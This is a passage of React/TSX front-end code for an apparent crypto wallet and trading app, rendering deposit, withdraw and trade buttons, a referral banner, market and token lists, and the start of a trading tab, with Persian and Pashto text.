                  <div className={`px-2.5 sm:px-4 py-0.5 pt-2.5 lg:pt-0.5 border-t lg:border-t-0 ${
                    theme === 'light' ? 'border-slate-200' : 'border-white/10'
                  }`}>
                    <span className="text-[11px] text-[#86868b] block font-sans">{t.marginLevel}</span>
                    <span className={`text-sm sm:text-base font-mono font-semibold block mt-0.5 ${
                      theme === 'light' ? 'text-[#0071e3]' : 'text-[#2997ff]'
                    }`}>
                      {activePositions.length > 0 ? '2,480%' : '100%'}
                    </span>
                  </div>
                </div>
              </div>

              {/* Apple Action Dock: Rounded-Full Sleek Buttons */}
              <div className="grid grid-cols-2 sm:grid-cols-3 lg:grid-cols-5 gap-2.5 sm:gap-3 mx-0" id="circular-action-buttons">
                <button 
                  onClick={() => setActiveDrawer('deposit')}
                  className="py-3 sm:py-3.5 px-3 sm:px-4 rounded-full bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium text-xs sm:text-sm transition-all duration-200 flex items-center justify-center gap-1.5 sm:gap-2 cursor-pointer transform hover:scale-[1.01] active:scale-[0.99]"
                >
                  <ArrowDownLeft className="w-4 h-4" />
                  <span>{t.deposit}</span>
                </button>

                <button 
                  onClick={() => {
                    setWithdrawStep('select-coin');
                    setActiveDrawer('withdraw');
                  }}
                  className={`py-3 sm:py-3.5 px-3 sm:px-4 rounded-full border font-medium text-xs sm:text-sm transition-all duration-200 flex items-center justify-center gap-1.5 sm:gap-2 cursor-pointer transform hover:scale-[1.01] active:scale-[0.99] ${
                    theme === 'light' 
                      ? 'bg-slate-100 hover:bg-slate-200 text-slate-800 border-slate-200' 
                      : 'bg-white/10 hover:bg-white/15 text-[#f5f5f7] border-white/10'
                  }`}
                >
                  <ArrowUpRight className="w-4 h-4 text-slate-400" />
                  <span>{t.withdrawFunds}</span>
                </button>

                <button 
                  onClick={() => {
                    setTradingCategory('margin');
                    setCurrentTab('trade');
                  }}
                  className={`py-3 sm:py-3.5 px-3 sm:px-4 rounded-full border font-medium text-xs sm:text-sm transition-all duration-200 flex items-center justify-center gap-1.5 sm:gap-2 cursor-pointer transform hover:scale-[1.01] active:scale-[0.99] ${
                    theme === 'light' 
                      ? 'bg-slate-100 hover:bg-slate-200 text-slate-800 border-slate-200' 
                      : 'bg-white/10 hover:bg-white/15 text-[#f5f5f7] border-white/10'
                  }`}
                >
                  <Compass className="w-4 h-4 text-slate-400" />
                  <span>{t.trade}</span>
                </button>

                <button 
                  type="button"
                  id="btn-open-mt5-broker"
                  onClick={() => setActiveDrawer('mt5')}
                  className={`py-3 sm:py-3.5 px-3 sm:px-4 rounded-full border font-medium text-xs sm:text-sm transition-all duration-200 flex items-center justify-center gap-1.5 sm:gap-2 cursor-pointer transform hover:scale-[1.01] active:scale-[0.99] ${
                    theme === 'light' 
                      ? 'bg-slate-100 hover:bg-slate-200 text-slate-800 border-slate-200' 
                      : 'bg-white/10 hover:bg-white/15 text-[#f5f5f7] border-white/10'
                  }`}
                  title="MetaTrader 5 (MT5)"
                >
                  <Server className="w-4 h-4 text-[#0071e3] dark:text-[#2997ff]" />
                  <span>MT5</span>
                </button>

                <button 
                  onClick={() => setCurrentTab('performance')}
                  className={`py-3 sm:py-3.5 px-3 sm:px-4 rounded-full border font-medium text-xs sm:text-sm transition-all duration-200 flex items-center justify-center gap-1.5 sm:gap-2 cursor-pointer transform hover:scale-[1.01] active:scale-[0.99] col-span-2 sm:col-span-1 ${
                    theme === 'light' 
                      ? 'bg-slate-100 hover:bg-slate-200 text-slate-800 border-slate-200' 
                      : 'bg-white/10 hover:bg-white/15 text-[#f5f5f7] border-white/10'
                  }`}
                >
                  <Sparkles className="w-4 h-4 text-slate-400" />
                  <span>{currentT.performance || 'Earn'}</span>
                </button>
              </div>

              {/* Gift Card Referral & Rewards Banner */}
              <div 
                onClick={() => setIsReferralModalOpen(true)}
                className={`border border-x-0 sm:border-x rounded-none sm:rounded-2xl p-4 flex items-center justify-between transition-all cursor-pointer group mx-0 ${
                  theme === 'light'
                    ? 'bg-[#fbfbfd] hover:bg-[#f5f5f7] border-slate-200 text-[#1d1d1f]'
                    : 'bg-[#161618] border-white/10 hover:border-white/20 text-[#f5f5f7]'
                }`}
                id="referral-accounts-banner"
              >
                <div className="flex items-center gap-3.5">
                  <div className={`w-10 h-10 rounded-2xl flex items-center justify-center shrink-0 border ${
                    theme === 'light'
                      ? 'bg-blue-50 text-[#0071e3] border-blue-100'
                      : 'bg-gradient-to-tr from-purple-500/20 to-blue-500/20 text-[#2997ff] border-white/10'
                  }`}>
                    <Gift className="w-5 h-5 text-[#2997ff]" />
                  </div>
                  <div>
                    <div className="flex items-center gap-2">
                      <span className={`text-sm font-semibold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                        <span className="md:hidden">{lang === 'ps' ? 'د بلنې کوډ' : lang === 'fa' ? 'کد معرف' : 'Referral Code'}</span>
                        <span className="hidden md:inline">{t.giftCardProgram}</span>
                      </span>
                      <span className="text-[10px] bg-[#0071e3] text-white px-2 py-0.5 rounded-full font-medium">
                        10% BONUS
                      </span>
                    </div>
                    <p className={`text-xs mt-0.5 hidden md:block ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                      {t.yourReferralCodeIs} <span className={`font-mono font-medium ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>{wallet.referralCode || generateReferralCode(wallet.walletId, wallet.realAccountNo)}</span> · {t.earn10BonusDesc}
                    </p>
                  </div>
                </div>
                <div className="flex items-center gap-2 shrink-0">
                  <span className="text-xs text-[#2997ff] font-medium hidden sm:inline">{t.viewDetails}</span>
                  <ChevronRight className={`w-4 h-4 text-[#86868b] group-hover:text-[#2997ff] transition-all ${isRtl ? 'rotate-180 group-hover:-translate-x-1' : 'group-hover:translate-x-1'}`} />
                </div>
              </div>
            </div>

            {/* ======================================================== */}
            {/* LIVE MARKET GLANCE (APPLE STOCKS STYLE STRIP) */}
            {/* ======================================================== */}
            <div className="space-y-2">
              <div className="flex items-center justify-between px-1">
                <span className="text-xs font-semibold text-[#86868b] uppercase tracking-wider font-sans">
                  {t.activeMarketsGlance}
                </span>
                <button
                  onClick={() => setCurrentTab('trade')}
                  className="text-xs text-[#2997ff] hover:underline font-medium flex items-center gap-1 cursor-pointer"
                >
                  {t.viewAllMarkets} <ChevronRight className={`w-3 h-3 ${isRtl ? 'rotate-180' : ''}`} />
                </button>
              </div>

              <div className="grid grid-cols-2 sm:grid-cols-4 gap-3">
                {['BTC', 'ETH', 'SOL', 'BNB'].map((sym) => {
                  const m = forexMarkets.find(item => item.symbol === sym) || forexMarkets[0];
                  if (!m) return null;
                  const isUp = (m.change || 0) >= 0;
                  const changeText = isUp ? `+${(m.change || 0).toFixed(2)}%` : `${(m.change || 0).toFixed(2)}%`;
                  const formattedPrice = m.price >= 1000 
                    ? `$${m.price.toLocaleString(undefined, { minimumFractionDigits: 2, maximumFractionDigits: 2 })}` 
                    : `$${m.price.toFixed(4)}`;
                  return (
                    <div
                      key={m.symbol}
                      onClick={() => {
                        setSelectedSymbol(m.symbol);
                        setCurrentTab('trade');
                      }}
                      className={`bg-[#161617] hover:bg-[#1c1c1e] border border-white/5 hover:border-white/15 p-3.5 rounded-2xl transition-all cursor-pointer ${isRtl ? 'text-right' : 'text-left'} group`}
                    >
                      <div className="flex items-center justify-between">
                        <span className="text-xs font-semibold text-white group-hover:text-[#2997ff] transition-colors">
                          {m.symbol}
                        </span>
                        <span className={`text-[10px] font-medium font-mono ${isUp ? 'text-emerald-400' : 'text-rose-400'}`}>
                          {changeText}
                        </span>
                      </div>
                      <div className="text-[11px] text-[#86868b] truncate mt-0.5">
                        {lang === 'fa' 
                          ? (sym === 'BTC' ? 'بیت‌کوین / دلار' : sym === 'ETH' ? 'اتریوم / دلار' : sym === 'SOL' ? 'سولانا' : 'بایننس کوین') 
                          : lang === 'ps' 
                          ? (sym === 'BTC' ? 'بټ‌کوین / ډالر' : sym === 'ETH' ? 'ایتیریم / ډالر' : sym === 'SOL' ? 'سولانا' : 'بایننس کوین') 
                          : m.name}
                      </div>
                      <div className="text-sm font-semibold font-mono text-white mt-2">
                        {formattedPrice}
                      </div>
                    </div>
                  );
                })}
              </div>
            </div>

            {/* ======================================================== */}
            {/* TOKENS & CURRENCIES (PHONE: MINIMAL TOKENS | DESKTOP: FULL WORKSPACE) */}
            {/* ======================================================== */}
            <div 
              className={`border border-x-0 sm:border-x rounded-none sm:rounded-3xl p-3 sm:p-6 shadow-sm transition-all mx-0 ${
                theme === 'light' ? 'bg-white border-black/10' : 'bg-[#161617] border-white/10'
              }`} 
              id="accounts-tokens-panel"
            >
                  {/* ======================================================== */}
                  {/* 1. MOBILE ONLY VIEW (فقط در پلتفورم گوشی) */}
                  {/* ======================================================== */}
                  <div className="block md:hidden space-y-3">
                    {/* Header: Just "Tokens" with no subtitle */}
                    <div className="border-b border-white/5 pb-2.5 flex items-center justify-between">
                      <h3 className={`text-base font-semibold tracking-tight ${
                        theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                      }`}>
                        Tokens
                      </h3>
                      <span className="text-[11px] font-mono px-2 py-0.5 rounded-full bg-blue-500/10 text-[#0071e3] dark:text-[#2997ff] font-medium border border-blue-500/20">
                        {walletAssets.length} {lang === 'ps' ? 'اسعار' : lang === 'fa' ? 'ارز' : 'Tokens'}
                      </span>
                    </div>

                    {/* Minimal Token Rows: Icon -> Name -> Balance below -> USD value opposite */}
                    {walletAssets.length > 0 ? (
                      <div className="divide-y divide-white/5">
                        {walletAssets.map(asset => {
                          const balanceValueUsd = asset.balance * asset.price;
                          const formattedBalance = asset.balance.toLocaleString('en-US', {
                            minimumFractionDigits: asset.decimals,
                            maximumFractionDigits: asset.decimals
                          });

                          return (
                            <div
                              key={asset.symbol}
                              className="flex items-center justify-between py-3 px-0.5"
                            >
                              {/* Left: Icon, Name next to it, Balance below it */}
                              <div className="flex items-center gap-3 min-w-0">
                                <div className={`w-10 h-10 rounded-2xl ${asset.iconColor} flex items-center justify-center font-bold text-base shrink-0 shadow-sm`}>
                                  {asset.iconText}
                                </div>
                                <div className="flex flex-col min-w-0">
                                  <span className={`font-semibold text-sm tracking-tight truncate ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                                    {asset.name}
                                  </span>
                                  <span className={`text-xs font-mono mt-0.5 ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                                    {formattedBalance} {asset.symbol}
                                  </span>
                                </div>
                              </div>

                              {/* Right: Dollar value opposite */}
                              <div className="text-right rtl:text-left shrink-0">
                                <span className={`text-sm font-semibold font-mono ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                                  ${balanceValueUsd.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
                                </span>
                              </div>
                            </div>
                          );
                        })}
                      </div>
                    ) : (
                      <div className="text-center py-6 space-y-2">
                        <p className={`text-xs ${theme === 'light' ? 'text-slate-500' : 'text-slate-400'}`}>
                          {lang === 'ps' ? 'په والټ کې هیڅ اسعار نشته' : lang === 'fa' ? 'هیچ ارزی با موجودی در کیف‌پول یافت نشد' : 'No assets with balance in wallet'}
                        </p>
                        <button
                          type="button"
                          onClick={() => {
                            setDepositAsset('USDT');
                            setDepositNetwork('TRC20');
                            setActiveDrawer('deposit');
                          }}
                          className="px-4 py-1.5 rounded-xl bg-[#0071e3] text-white text-xs font-medium cursor-pointer shadow-sm"
                        >
                          {lang === 'ps' ? 'واریز کول' : lang === 'fa' ? 'واریز رمزارز' : 'Deposit'}
                        </button>
                      </div>
                    )}
                  </div>

                  {/* ======================================================== */}
                  {/* 2. DESKTOP VIEW (صفحه نمایش کامپیوتر و تبلت) */}
                  {/* ======================================================== */}
                  <div className="hidden md:block space-y-4">
                    {/* Top Header */}
                    <div className="flex items-center justify-between gap-3 border-b border-white/5 pb-4">
                      <div>
                        <div className="flex items-center gap-2.5">
                          <div className="w-8 h-8 rounded-xl bg-blue-500/10 text-[#0071e3] dark:text-[#2997ff] flex items-center justify-center">
                            <Coins className="w-4 h-4" />
                          </div>
                          <h3 className={`text-base sm:text-lg font-semibold tracking-tight ${
                            theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                          }`}>
                            {lang === 'ps' ? 'د شته اسعارو لست' : lang === 'fa' ? 'لیست ارزهای موجود' : 'Available Currencies'}
                          </h3>
                          <span className="text-[11px] font-mono px-2.5 py-0.5 rounded-full bg-blue-500/10 text-[#0071e3] dark:text-[#2997ff] font-medium border border-blue-500/20">
                            {filteredAssets.length} {lang === 'ps' ? 'اسعار' : lang === 'fa' ? 'ارز' : 'Assets'}
                          </span>
                        </div>
                        <p className={`text-xs mt-1 ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                          {lang === 'ps' 
                            ? 'په والټ کې د شته ډیجیټل اسعارو ژوندی لست، بیلانس او د بازار قیمتونه' 
                            : lang === 'fa' 
                            ? 'فهرست دارایی‌های رمزارز با موجودی کیف پول و نرخ‌های زنده بازار' 
                            : 'Live digital asset balances, contract addresses, and real-time market prices'}
                        </p>
                      </div>

                      {/* Filter Pills */}
                      <div className="flex items-center gap-1.5">
                        {(['all', 'stable', 'crypto'] as const).map(tab => {
                          const isActive = assetCategoryFilter === tab;
                          const label = tab === 'all' 
                            ? (lang === 'ps' ? 'ټول' : lang === 'fa' ? 'همه' : 'All')
                            : tab === 'stable'
                            ? (lang === 'ps' ? 'سټیبل کوینز' : lang === 'fa' ? 'استیبل‌کوین‌ها' : 'Stablecoins')
                            : (lang === 'ps' ? 'اصلي کریپټو' : lang === 'fa' ? 'رمزارزهای اصلی' : 'Major Crypto');
                          return (
                            <button
                              key={tab}
                              onClick={() => setAssetCategoryFilter(tab)}
                              className={`px-3 py-1.5 rounded-full text-xs font-medium transition-all cursor-pointer ${
                                isActive
                                  ? 'bg-[#0071e3] text-white shadow-sm'
                                  : theme === 'light'
                                  ? 'bg-slate-100 text-slate-600 hover:text-slate-900'
                                  : 'bg-white/5 text-[#86868b] hover:text-white hover:bg-white/10'
                              }`}
                            >
                              {label}
                            </button>
                          );
                        })}
                      </div>
                    </div>

                    {/* Search Bar */}
                    <div className="relative">
                      <Search className={`w-4 h-4 absolute ${isRtl ? 'right-3.5' : 'left-3.5'} top-1/2 -translate-y-1/2 text-[#86868b]`} />
                      <input
                        type="text"
                        value={assetSearchQuery}
                        onChange={(e) => setAssetSearchQuery(e.target.value)}
                        placeholder={lang === 'ps' ? 'د اسعارو، شبکې یا نماد لټون...' : lang === 'fa' ? 'جستجوی نام ارز، نماد یا شبکه...' : 'Search coin name, symbol or network...'}
                        className={`w-full ${isRtl ? 'pr-10 pl-9' : 'pl-10 pr-9'} py-2.5 rounded-2xl text-xs sm:text-sm font-sans transition-all outline-none border ${
                          theme === 'light'
                            ? 'bg-slate-50 border-slate-200 text-[#1d1d1f] focus:bg-white focus:border-[#0071e3]'
                            : 'bg-[#1c1c1e] border-white/10 text-white focus:bg-[#202023] focus:border-[#2997ff]'
                        }`}
                      />
                      {assetSearchQuery && (
                        <button
                          onClick={() => setAssetSearchQuery('')}
                          className={`absolute ${isRtl ? 'left-3' : 'right-3'} top-1/2 -translate-y-1/2 text-slate-400 hover:text-white p-0.5 cursor-pointer`}
                        >
                          <X className="w-3.5 h-3.5" />
                        </button>
                      )}
                    </div>

                    {/* Desktop Rich Assets Table */}
                    {filteredAssets.length > 0 ? (
                      <div className="space-y-2">
                        {filteredAssets.map(asset => {
                          const isUp = asset.change >= 0;
                          const changeStr = isUp ? `+${asset.change.toFixed(2)}%` : `${asset.change.toFixed(2)}%`;
                          const isCopied = copiedAssetSymbol === asset.symbol;
                          const localizedName = lang === 'ps' ? asset.namePs : lang === 'fa' ? asset.nameFa : asset.name;
                          const balanceValueUsd = asset.balance * asset.price;
                          const formattedBalance = asset.balance.toLocaleString('en-US', {
                            minimumFractionDigits: asset.decimals,
                            maximumFractionDigits: asset.decimals
                          });
                          const formattedPrice = asset.price >= 1000
                            ? `$${asset.price.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}`
                            : `$${asset.price.toFixed(4)}`;

                          return (
                            <div
                              key={asset.symbol}
                              className={`p-3.5 sm:p-4 rounded-2xl border transition-all flex items-center justify-between gap-3 group ${
                                theme === 'light'
                                  ? 'bg-[#fbfbfd] hover:bg-slate-100/80 border-slate-200/80'
                                  : 'bg-[#1c1c1e]/70 hover:bg-[#202023] border-white/5 hover:border-white/15'
                              }`}
                            >
                              {/* Left: Coin Icon & Name */}
                              <div className="flex items-center gap-3 min-w-[200px]">
                                <div className={`w-10 h-10 rounded-2xl ${asset.iconColor} flex items-center justify-center font-bold text-base shrink-0 shadow-sm`}>
                                  {asset.iconText}
                                </div>
                                <div className="space-y-0.5 min-w-0">
                                  <div className="flex items-center gap-2">
                                    <span className={`font-semibold text-sm tracking-tight ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                                      {asset.symbol}
                                    </span>
                                  </div>
                                  <div className={`text-xs truncate ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>
                                    {localizedName}
                                  </div>
                                </div>
                              </div>

                              {/* Center-Left: Price & 24h Change */}
                              <div className="flex items-center gap-4 min-w-[150px]">
                                <div>
                                  <span className={`text-sm font-semibold font-mono block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                                    {formattedPrice}
                                  </span>
                                  <span className={`text-[10px] font-mono font-medium flex items-center gap-0.5 ${isUp ? 'text-emerald-400' : 'text-rose-400'}`}>
                                    {isUp ? <TrendingUp className="w-3 h-3" /> : <TrendingDown className="w-3 h-3" />}
                                    {changeStr}
                                  </span>
                                </div>
                              </div>

                              {/* Right: User Balance & Quick Swap Action */}
                              <div className="flex items-center gap-3 shrink-0">
                                <div className="flex flex-col items-end">
                                  <div className={`text-sm font-semibold font-mono ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                                    {formattedBalance} <span className="text-[10px] text-[#86868b] font-sans">{asset.symbol}</span>
                                  </div>
                                  <div className="text-[11px] font-mono text-[#86868b]">
                                    ≈ ${balanceValueUsd.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
                                  </div>
                                </div>
                                <button
                                  type="button"
                                  onClick={(e) => {
                                    e.stopPropagation();
                                    setSpotFromCoin(asset.symbol);
                                    setSpotToCoin(asset.symbol === 'USDT' ? 'BNB' : 'USDT');
                                    setSelectedSymbol(asset.tradeSymbol || asset.symbol);
                                    setTradingCategory('spot');
                                    setCurrentTab('trade');
                                  }}
                                  className={`p-2 rounded-xl border text-xs font-medium transition-all cursor-pointer flex items-center gap-1 ${
                                    theme === 'light'
                                      ? 'bg-white hover:bg-slate-100 text-[#0071e3] border-slate-200 shadow-2xs'
                                      : 'bg-white/5 hover:bg-white/10 text-[#2997ff] border-white/10'
                                  }`}
                                  title={lang === 'fa' ? `تبدیل و فروش ${asset.symbol}` : `Swap ${asset.symbol}`}
                                >
                                  <RefreshCw className="w-3.5 h-3.5" />
                                  <span className="hidden sm:inline text-[11px] font-semibold">{lang === 'fa' ? 'تبدیل' : lang === 'ps' ? 'تبادله' : 'Swap'}</span>
                                </button>
                              </div>
                            </div>
                          );
                        })}
                      </div>
                    ) : (
                      <div className="text-center py-10 space-y-3">
                        <Coins className="w-10 h-10 mx-auto text-[#86868b] opacity-40" />
                        <p className={`text-sm ${theme === 'light' ? 'text-slate-500' : 'text-slate-400'}`}>
                          {lang === 'ps' ? 'په والټ کې هیڅ اسعار نشته' : lang === 'fa' ? 'هیچ ارزی با موجودی در کیف‌پول یافت نشد' : 'No assets with balance in wallet'}
                        </p>
                        <button
                          type="button"
                          onClick={() => {
                            setDepositAsset('USDT');
                            setDepositNetwork('TRC20');
                            setActiveDrawer('deposit');
                          }}
                          className="px-4 py-2 rounded-xl bg-[#0071e3] text-white text-xs font-medium cursor-pointer shadow-sm hover:opacity-90 inline-flex items-center gap-1.5"
                        >
                          <ArrowDownLeft className="w-3.5 h-3.5" />
                          <span>{lang === 'ps' ? 'واریز کول' : lang === 'fa' ? 'واریز رمزارز' : 'Deposit Crypto'}</span>
                        </button>
                      </div>
                    )}
                  </div>
                </div>

            {/* ======================================================== */}
            {/* APPLE SECURITY & INSTITUTIONAL TRUST DECK */}
            {/* ======================================================== */}
            <div className="grid grid-cols-1 sm:grid-cols-3 gap-3 pt-1">
              <div className="bg-[#161617] border border-white/5 rounded-2xl p-4 flex items-center gap-3">
                <div className="w-8 h-8 rounded-xl bg-blue-500/10 text-[#2997ff] flex items-center justify-center shrink-0">
                  <ShieldCheck className="w-4 h-4" />
                </div>
                <div>
                  <div className="text-xs font-semibold text-white">{t.secureEnclave || (lang === 'ps' ? 'خوندي هارډویري ساتنه' : lang === 'fa' ? 'حفاظت سخت‌افزاری امن' : 'Secure Enclave')}</div>
                  <div className="text-[10px] text-[#86868b]">{lang === 'ps' ? 'د کریپټوګرافیک هارډویر سیف' : lang === 'fa' ? 'صندوق رمزنگاری سخت‌افزاری' : 'Hardware cryptographic vault'}</div>
                </div>
              </div>

              <div className="bg-[#161617] border border-white/5 rounded-2xl p-4 flex items-center gap-3">
                <div className="w-8 h-8 rounded-xl bg-emerald-500/10 text-emerald-400 flex items-center justify-center shrink-0">
                  <TrendingUp className="w-4 h-4" />
                </div>
                <div>
                  <div className="text-xs font-semibold text-white">{lang === 'ps' ? 'بازار ته مستقیم لاسرسی (DMA)' : lang === 'fa' ? 'دسترسی مستقیم به بازار (DMA)' : 'Direct Market Access'}</div>
                  <div className="text-[10px] text-[#86868b]">{lang === 'ps' ? 'په میلی‌ثانیه کې چټک امر' : lang === 'fa' ? 'مسیریابی میلی‌ثانیه‌ای سفارشات' : 'Sub-millisecond routing'}</div>
                </div>
              </div>

              <div className="bg-[#161617] border border-white/5 rounded-2xl p-4 flex items-center gap-3">
                <div className="w-8 h-8 rounded-xl bg-purple-500/10 text-purple-400 flex items-center justify-center shrink-0">
                  <Lock className="w-4 h-4" />
                </div>
                <div>
                  <div className="text-xs font-semibold text-white">{lang === 'ps' ? 'د لومړۍ درجې سړه ذخیره' : lang === 'fa' ? 'نگهداری در کیف پول سرد' : 'Tier-1 Cold Custody'}</div>
                  <div className="text-[10px] text-[#86868b]">{lang === 'ps' ? 'د پیرودونکو جلا شوې پانګه' : lang === 'fa' ? 'تفکیک کامل سرمایه مشتریان' : 'Segregated client capital'}</div>
                </div>
              </div>
            </div>

          </>
        )}
          </div>
        )}

        {/* ======================================= */}
        {/* 2. TRADE TAB (APPLE PRO TERMINAL STYLE) */}
        {/* ======================================= */}
        {currentTab === 'trade' && (
          <div className="space-y-4 animate-fade-in w-full p-0 m-0" id="view-trade">
            
            {/* Trading Instruments Split Layout: Chart (12 cols mobile, 8 cols lg), Order Book (6 cols mobile, 2 cols lg), Trade Ticket (6 cols mobile, 2 cols lg) */}
            <div className={`grid grid-cols-12 gap-0 border-0 lg:border rounded-none m-0 p-0 ${
              theme === 'light'
                ? 'bg-white lg:border-[#e5e5ea] lg:shadow-[0_4px_24px_rgba(0,0,0,0.06)]'
                : 'bg-transparent lg:bg-[#161617]/90 lg:backdrop-blur-2xl lg:border-white/10 lg:shadow-[0_12px_40px_rgba(0,0,0,0.4)]'
            }`} id="trade-split-layout">
              
              {/* Top Sub-Nav: Spot & Futures Tabs (Simpler Design, Compact, Same Font Size, Non-Apple) */}
              <div className={`col-span-12 flex items-center px-3 py-1.5 border-b ${
                theme === 'light' ? 'bg-white border-[#e5e5ea]' : 'bg-transparent border-white/10'
              }`} id="trade-top-spot-futures-nav">
                <div className="flex items-center gap-5">
                  <button
                    type="button"
                    onClick={() => setTradingCategory('spot')}
                    className={`py-1 text-xs font-semibold transition-colors cursor-pointer border-b-2 ${
                      tradingCategory === 'spot'
                        ? theme === 'light' ? 'border-[#0071e3] text-[#0071e3]' : 'border-blue-500 text-blue-400'
                        : theme === 'light' ? 'border-transparent text-[#6e6e73] hover:text-[#1d1d1f]' : 'border-transparent text-[#86868b] hover:text-white'
                    }`}
                  >
                    <span>{lang === 'fa' ? 'اسپات' : lang === 'ps' ? 'سپاټ' : 'Spot'}</span>
                  </button>
                  <button
                    type="button"
                    onClick={() => setTradingCategory('margin')}
                    className={`py-1 text-xs font-semibold transition-colors cursor-pointer border-b-2 ${
                      tradingCategory === 'margin'
                        ? theme === 'light' ? 'border-[#0071e3] text-[#0071e3]' : 'border-blue-500 text-blue-400'
                        : theme === 'light' ? 'border-transparent text-[#6e6e73] hover:text-[#1d1d1f]' : 'border-transparent text-[#86868b] hover:text-white'
                    }`}
                  >
                    <span>{lang === 'fa' ? 'فیوچرز' : lang === 'ps' ? 'فیوچرز' : 'Futures'}</span>
                  </button>
                </div>
              </div>

              {/* Header Bar: Symbol & Filter on left, Trade & Chart toggle on right (Same Row) */}
              <div className={`col-span-12 flex flex-col gap-2 w-full pb-2 border-b mb-0 px-3 pt-2 ${
                theme === 'light' ? 'border-[#e5e5ea] bg-white' : 'border-white/10 bg-transparent'
              }`} id="tradingview-stats-header">
                <div className="flex flex-row items-center gap-2.5 w-full justify-between">
                  <div className="flex items-center gap-2">
                    
                    {/* Symbol Selector: Digital Currencies Only */}
                    <div className="flex items-center gap-1 cursor-pointer">
                      <select
                        value={selectedSymbol}
                        onChange={(e) => {
                          setSelectedSymbol(e.target.value);
                        }}
                        className={`bg-transparent text-sm sm:text-base font-bold focus:outline-none cursor-pointer tracking-tight ${
                          theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                        }`}
                      >
                        {forexMarkets.map(market => (
                          <option key={market.symbol} value={market.symbol} className={theme === 'light' ? 'bg-white text-[#1d1d1f]' : 'bg-[#1c1c1f] text-white'}>
                            {formatDisplaySymbol(market.symbol)}
                          </option>
                        ))}
                      </select>
                      <ChevronDown className={`w-3.5 h-3.5 pointer-events-none ${theme === 'light' ? 'text-[#86868b]' : 'text-[#86868b]'}`} />
                    </div>

                    {/* Categories Segmented Filter: Desktop only */}
                    <div className={`hidden md:flex gap-px p-0.5 border rounded-xl backdrop-blur-md ${
                      theme === 'light' ? 'bg-[#f2f2f7] border-[#e5e5ea]' : 'bg-black/40 border-white/10'
                    }`}>
                      {[
                        { id: "all", label: lang === 'fa' ? "همه رمزارزها" : "All Crypto" },
                        { id: "major", label: lang === 'fa' ? "اصلی" : "Major" }
                      ].map(tab => {
                        const isActive = symbolTabFilter === tab.id;
                        return (
                          <button
                            key={tab.id}
                            type="button"
                            onClick={() => {
                              setSymbolTabFilter(tab.id);
                              if (tab.id === "major" && !['BTC', 'ETH', 'SOL', 'BNB'].includes(selectedSymbol)) {
                                setSelectedSymbol('BTC');
                              }
                            }}
                            className={`px-2.5 py-1 rounded-lg text-[11px] font-medium transition-all duration-200 cursor-pointer ${
                              isActive 
                                ? "bg-[#0071e3] text-white font-semibold shadow-sm" 
                                : theme === 'light'
                                  ? "text-[#6e6e73] hover:text-[#1d1d1f] hover:bg-black/5"
                                  : "text-[#86868b] hover:text-white hover:bg-white/5"
                            }`}
                          >
                            {tab.label}
                          </button>
                        );
                      })}
                    </div>
                  </div>

                  {/* Mobile View Toggle: Chart vs Trade (Placed lower down, same row as Symbol selector / هم رده با انتخاب ارز) */}
                  <div className="flex md:hidden items-center gap-1">
                    <button
                      type="button"
                      onClick={() => setMobileTradeViewTab('panel')}
                      className={`px-2 py-1 rounded text-xs font-medium transition-colors cursor-pointer flex items-center gap-1 ${
                        mobileTradeViewTab === 'panel'
                          ? theme === 'light' ? 'bg-[#0071e3] text-white' : 'bg-blue-600 text-white'
                        : theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'
                      }`}
                      aria-label="Trading Panel"
                    >
                      <SlidersHorizontal className="w-3.5 h-3.5" />
                      <span>{lang === 'fa' ? 'معامله' : 'Trade'}</span>
                    </button>
                    <button
                      type="button"
                      onClick={() => setMobileTradeViewTab('chart')}
                      className={`px-2 py-1 rounded text-xs font-medium transition-colors cursor-pointer flex items-center gap-1 ${
                        mobileTradeViewTab === 'chart'
                          ? theme === 'light' ? 'bg-[#0071e3] text-white' : 'bg-blue-600 text-white'
                        : theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'
                      }`}
                      aria-label="Chart"
                    >
                      <CandlestickChart className="w-3.5 h-3.5" />
                      <span>{lang === 'fa' ? 'چارت' : 'Chart'}</span>
                    </button>
                  </div>
                </div>

                {/* Market Stats Bar: Numbers & Prices below completely removed in mobile mode */}
                <div className="hidden md:flex flex-wrap items-center gap-x-2.5 sm:gap-x-3.5 gap-y-1.5 w-full pt-1">
                  {/* Mark */}
                  <div className="flex items-center gap-1.5">
                    <span className={`text-[9px] uppercase font-medium tracking-wider font-sans ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>{lang === 'ps' ? 'بیه' : lang === 'fa' ? 'قیمت مبنا' : 'Mark'}</span>
                    <span className={`font-mono text-[11px] sm:text-xs font-semibold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>{tradeStats.formattedMark}</span>
                  </div>
                  <div className={`h-3 w-px ${theme === 'light' ? 'bg-[#e5e5ea]' : 'bg-white/10'}`} />

                  {/* 24h Change */}
                  <div className="flex items-center gap-1.5">
                    <span className={`text-[9px] uppercase font-medium tracking-wider font-sans ${theme === 'light' ? 'text-[#6e6e73]' : 'text-[#86868b]'}`}>{lang === 'ps' ? 'د ۲۴ ساعت بدلون' : lang === 'fa' ? 'تغییرات ۲۴ ساعته' : '24h Change'}</span>
                    <span className={`font-mono text-[11px] sm:text-xs font-semibold ${
                      tradeStats.pctChange >= 0 
